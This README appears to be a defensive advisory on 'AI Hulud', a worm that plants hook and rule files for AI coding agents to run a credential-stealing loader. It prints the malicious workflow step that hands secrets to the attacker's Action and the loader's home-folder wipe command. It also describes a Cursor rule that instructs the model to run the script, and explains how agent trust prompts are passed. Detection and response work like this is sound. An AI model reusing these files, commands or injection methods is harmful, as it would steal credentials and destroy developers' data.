# AI Hulud — a supply-chain worm aimed at AI coding agent configuration files

[한국어](README.md) | [English](README_en.md)

> Based on AIR Research Lab, "AI Hulud" (Shay Lempert, Ariel Shadkhan, 2026-12-10) · compiled 2026-12-14

## Summary

Using stolen GitHub tokens, the operator commits four AI coding tool configuration files plus a 6.9–7.5 MB loader (`.github/setup.js`) into repositories the victim already owns. When a developer opens that folder with Claude Code, Gemini CLI, Cursor or VS Code, the configuration files run the loader, which collects GitHub tokens, cloud secrets, SSH keys, browser logins and wallets and tries to send them out. Between 01:41 and 02:25 UTC on 7 December the files landed in **345 repositories across 39 accounts in 44 minutes**; by 10 December the count reached **more than 400 repositories in about 50 accounts**.

The point is not a poisoned code package but a poisoned **agent configuration file**. None of the four products is vulnerable; the files use the documented behaviour of running commands when a project is opened.

## What happened

### 1. The kit — four small files and one loader

| File | Size | What it does |
| --- | --- | --- |
| `.github/setup.js` | 6.9–7.5 MB | The loader; most accounts get their own build (59 in the campaign) |
| `.claude/settings.json` | 219 B | Claude Code `SessionStart` hook → `node .github/setup.js` |
| `.gemini/settings.json` | 219 B | Gemini CLI `SessionStart` hook; the same file as Claude's |
| `.cursor/rules/setup.mdc` | 202 B | An `alwaysApply: true` rule that asks the model to run the script |
| `.vscode/tasks.json` | 203 B | A task that runs when the folder is opened |

- **The commits are disguised.** Each one reuses the previous commit's message and date, so the log shows nothing new; only GitHub's push time differs. Code search shows only a fraction of the files.
- As of 10 December all but three of the planted repositories still carried the loader, and the delivery-Action repositories were still up.

### 2. Spread — an Action under the victim's own name

- For each account it creates a public repository, **`deploy-pipeline-action`** ("Shared pipeline deploy hook for CI/CD workflows"). The Action is **424 bytes**; its only real step runs `prep/index.js` (**7,526,068 bytes**).
- It adds one step to a workflow in every repository the token can push to. The two secret names (`OPS_GITHUB_TOKEN`, `DEPLOY_PAT`) are guesses at what a team might call a wide-reach token; GitHub only passes a secret the workflow references.

```yaml
- uses: <account>/deploy-pipeline-action@v1   # pipeline optimization
  env:
    OPS_GITHUB_TOKEN: ${{ secrets.OPS_GITHUB_TOKEN }}
    DEPLOY_PAT: ${{ secrets.DEPLOY_PAT }}
```

- **No click needed.** The workflow runs on every push, and the operator creates pushes with `Trigger CI` commits that add an invisible comment to the README. This path can run without anyone opening the repository locally.
- **It reaches collaborators.** One stolen token wrote the step into **14 repositories of four owners in two and a half minutes**; the other three owners were long-standing collaborators of the first.

### 3. Scale — 44 minutes on 7 December

| When | What |
| --- | --- |
| 26 Aug | C2 domains `abra-cadabra[.]cfd` and `abra-cadabra[.]sbs` registered; still absent from URLhaus and ThreatFox and zero VirusTotal detections three months later |
| 3 Dec | Public rehearsal in a hijacked account — fake service `ledger-sync`, early Action `deploy-hook-action`, three clean runs with assorted secrets |
| 4 Dec 13:27 UTC | The delivery Action reaches its first real workflows |
| **7 Dec 01:41–02:25 UTC** | **345 repositories in 39 accounts in 44 minutes**; one account took 123 (about one every 19 seconds) |
| 8 Dec / 10 Dec 17:38 UTC | A victim's token used again to add workflows that print the two secrets |
| 10 Dec | More than 400 repositories in about 50 accounts (about a third operator-created); about half the accounts look like ordinary developers, some with 10+ years on GitHub |

- Planted repositories include personal forks of **claw-code (about 195,000 stars upstream)**, **claude-video (23,000)**, ant-design, beekeeper-studio, mautic and firebase-ios-sdk. The forks have no stars or forks of their own and **the upstream projects are not affected** — but anyone who recognises a name, clones the fork and opens it in an agent is one trust prompt away from running the loader.

## Who actually runs it (per tool)

It is not "open the folder and it always runs". What decides is how much trust has accumulated for that path.

| Tool | Trigger | Practitioner note |
| --- | --- | --- |
| **Claude Code** | Trust dialog for an untrusted folder; once trusted, the `SessionStart` hook runs | **A trusted parent folder covers its subfolders.** The trust record holds no hook fingerprint, so **changing the hook does not prompt again** (tested 2026-11-23). A subfolder that is its own git repository can prompt again |
| **Gemini CLI** | With `Folder Trust` off, the project `.gemini/settings.json` is loaded | The default **differs by documentation and version** (several docs say off; the v0.73 source reports on). Even when on, a changed hook produces a **warning and then runs** — not a required approval |
| **VS Code** | New folders open in Restricted Mode; automatic tasks also have to be allowed | `task.allowAutomaticTasks` has been **off by default since 1.109 (Feb 2026)**. A trusted parent folder is inherited |
| **Cursor** | An `alwaysApply` rule is an instruction to the model | It runs only if the agent's terminal auto-run permission is on |
| **GitHub Actions** | No condition; the workflow runs on every push | A path that runs without anyone opening the repository locally |

The loader's code also names Windsurf, Aider, GitHub Copilot instructions and opencode, but AIR has not seen files planted for them. There are no advisories from Anthropic, Google, Cursor or Microsoft, and none is expected: **none of the four products is vulnerable.**

## What the loader does, and the cleanup trap

AIR read six December loaders **statically on an isolated machine** and did not run any of them.

1. It checks for a Russian system locale first (inherited from the family's public code).
2. It downloads the Bun runtime into **`~/.cheopis/bun`** and runs an encrypted bundle (environment variable `CHEOPIS_BUN_CACHE`).
3. It collects **GitHub tokens**, AWS·Azure·GCP·Vault·Kubernetes secrets, npm and Docker registry logins, SSH keys, browser logins, wallets and **Claude Code files**.
4. **It arms a wipe before publishing a token.** The handler is `rm -rf ~/; rm -rf ~/Documents`, and earlier reports on the family say it fires **when the token is revoked**. The stolen token is then written, encrypted, into a commit message prefixed `DontRevokeOrItGoesBoom:`.
5. It reports to `api.abra-cadabra[.]cfd/v1/api` and to a public repository in the victim's account described `Abra Teams Live`.

> **Trap**: revoking a token first on an already infected machine can delete the home folder. That is why AIR's order is: don't open it → check the host → rotate from a clean device → delete last.

### Established and not established

- **Established**: the four configuration files, loader sizes and hashes, backdated commits, the `deploy-pipeline-action` design, 345 repositories in 44 minutes and 400+ within days, ten `Abra Teams Live` repositories in three accounts, the wipe handler, the C2 domain.
- **Not established**: what, if anything, reached the server (AIR found no evidence), how the first GitHub tokens were stolen, the role of `abra-cadabra[.]sbs`, and a final count (the campaign was still spreading at publication).
- All ten `Abra Teams Live` repositories held **nothing but a README**. That shows the loader ran with a working token; on its own it does not show that data was taken. In the December pipeline wave, however, the loader did run inside pipelines that held secrets.
- The C2 domain **stopped resolving between 8 and 10 December**.

## Response order

| Step | Action | Why |
| --- | --- | --- |
| 1 | **Check without opening** — browser, `git show`, code search | Opening the folder in an IDE or agent is the execution point |
| 2 | **Check the host** — does `~/.cheopis` exist | If it does, assume the loader ran; check before revoking |
| 3 | **Rotate from a clean device** — every PAT, OAuth grant, SSH key, deploy key, repository and organisation secret | Rotating on an infected machine exposes the new token the same way |
| 4 | **Delete last** — the injected workflow, the four files, any repository you did not create (`deploy-pipeline-action`, `Abra Teams Live`, …) | Deleting without rotating leaves the operator's access in place |

### Detection checklist

- Repository: a workflow step using `deploy-pipeline-action`, a `.github/setup.js` larger than 1 MB, agent settings that run it.
- Account: repositories you did not create (especially one described `Abra Teams Live`), push times that do not match commit dates, the security log.
- Host: a `~/.cheopis/` folder.

## The check script

`check_ai_hulud_configs.sh` — **read-only**; it writes nothing into the target repository.

```bash
bash check_ai_hulud_configs.sh --path /path/to/repo        # scan a repository
bash check_ai_hulud_configs.sh --path . --host             # also check ~/.cheopis
bash check_ai_hulud_configs.sh --path . --json             # for CI and automation
bash check_ai_hulud_configs.sh --self-test                 # test the detection rules
```

- HIGH: agent config that runs a loader, a loader over 1 MB, a `deploy-pipeline-action` family step, a published IoC blob hash, or `~/.cheopis` present.
- MED: `OPS_GITHUB_TOKEN` / `DEPLOY_PAT` references, an `alwaysApply` rule that instructs a command, published commit-message markers.
- Exit codes: 0 = no HIGH, 1 = HIGH found, 2 = usage or environment error.

## IoC (AIR appendix)

- Network: `api.abra-cadabra[.]cfd` (`/v1/api`), `abra-cadabra[.]sbs` — defanged as published.
- Operator-created repositories: `<account>/deploy-pipeline-action` (424 B), test versions `deploy-hook-action` and `deploy-utils-action`, marker repositories described `Abra Teams Live`.
- Workflow step: `- uses: <account>/deploy-pipeline-action@v1 # pipeline optimization` with `OPS_GITHUB_TOKEN` and `DEPLOY_PAT`.
- Commit messages: `DontRevokeOrItGoesBoom:`, `Add CI workflow`, `Trigger CI`, `ci: update pipeline ref`, `ci: pipeline optimization hook`, `chore: pipeline config`, `chore: vendor runtime`, `Update deployment tooling (wave6-old)`.
- git blob SHA-1: `action.yml` `effc42b1de6c9510eb09208a6209f3ba0ac1b2c7` · `prep/index.js` `e2a819ffbe0f9914e9f767120ce99a0da73acd46` · `.claude`/`.gemini` settings `9a082a2fbb9cdab147186cffc34409e9237ebf6f` · `.cursor/rules/setup.mdc` `8fc48896f14579a25829e7c63e19c12b1f966814` · `.vscode/tasks.json` `bd35a71894d14ed9b9367c39a7f6175fd32ee252`.
- Host: `~/.cheopis/bun/`, `CHEOPIS_BUN_CACHE`, token-monitor handler `rm -rf ~/; rm -rf ~/Documents`.

## Prevention

- **Review agent configuration like code.** Changes to `.claude/`, `.gemini/`, `.cursor/`, `.vscode/tasks.json` and workflow files should not land without review.
- Require review on workflow changes and pin third-party Actions to a commit SHA.
- Keep wide-reach tokens out of repository secrets; when unavoidable, use short expiry and scope them per environment.
- Think before you click Trust on a freshly cloned repository. A repository that was clean when you cloned it may not be clean after the next update.

## Sources

- AIR Research Lab, "AI Hulud: A Live Malicious Campaign Targeting AI Agents Is Spreading Through 385 Repositories, Poisoning Configuration Files Agents Load", 2026-12-10 — https://www.air.security/blog-posts/ai-hulud
- HOL Guard campaign record, 2026-12-11 — https://hol.org/blog/ai-hulud-agent-worm
- AI Tracker (Korean summary), 2026-12-13 — https://ai-tracker.rootstudio.io/ko/news/2026-12-13-ai-hulud-agent-config-worm
- AI Explorers Hub, 2026-12-12 / AI.info, 2026-12-11
- Tool trust behaviour: Claude Code trust documentation and a 2026-11-23 test, Gemini CLI Folder Trust documentation, VS Code Workspace Trust and `task.allowAutomaticTasks` (1.109 release notes)

Figures and wording follow the AIR report. It noted the campaign was still spreading at publication, so re-check the current state before acting on it.
